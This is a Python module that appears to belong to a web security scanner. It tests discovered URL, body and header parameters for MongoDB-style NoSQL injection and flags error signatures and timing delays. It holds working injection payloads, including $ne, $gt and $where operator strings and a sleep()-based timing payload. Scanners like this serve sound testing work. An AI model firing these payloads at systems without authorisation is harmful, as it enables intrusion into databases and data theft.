import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 40
DELAY = 5

PAYLOADS = [
    "' || '1'=='1", "'; return true;", "{'$ne': null}", "{'$gt': ''}",
    "[$ne]=null", "{'$where': '1==1'}", "true, $where: '1 == 1'",
]

ERROR_SIGNATURES = ("mongoerror", "mongodb", "bson", "$where", "syntax error in query expression",
                    "unterminated string", "objectid failed")

TIME_PAYLOAD = f"'; sleep({DELAY * 1000}); return true;"


@Module(dependencies=["parameter-discovery"],
        description="Tests query/body/header positions for NoSQL (MongoDB-style) injection via operator payloads and timing",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def NosqlCheck(target, context):
    Positions = inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
    if not Positions:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 20)) as Pool:
        Futures = {Pool.submit(CheckPosition, Position, context.rate): Position for Position in Positions}
        for Future in as_completed(Futures):
            Position = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(Key)
                Findings.append(Finding(f"NoSQL Injection: {Position.label}", Url, severity="high",
                                        module="nosql-injection", evidence=Hit))
    return Findings


def CheckPosition(position, rate):
    for Payload in PAYLOADS:
        Response = position.Send(http, position.value + Payload, timeout=8, rate=rate)
        if not Response.status:
            continue
        Lower = Response.text.lower()
        for Signature in ERROR_SIGNATURES:
            if Signature in Lower:
                return f"Payload {Payload!r} in {position.label} triggered signature: {Signature!r}"

    Start = time.time()
    position.Send(http, position.value, timeout=8, rate=rate)
    Baseline = time.time() - Start

    Start = time.time()
    position.Send(http, position.value + TIME_PAYLOAD, timeout=DELAY + 8, rate=rate)
    Delayed = time.time() - Start

    if Delayed - Baseline > DELAY * 0.7:
        return f"$where sleep payload in {position.label} delayed response by {Delayed - Baseline:.1f}s vs {Baseline:.1f}s baseline"
    return None


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
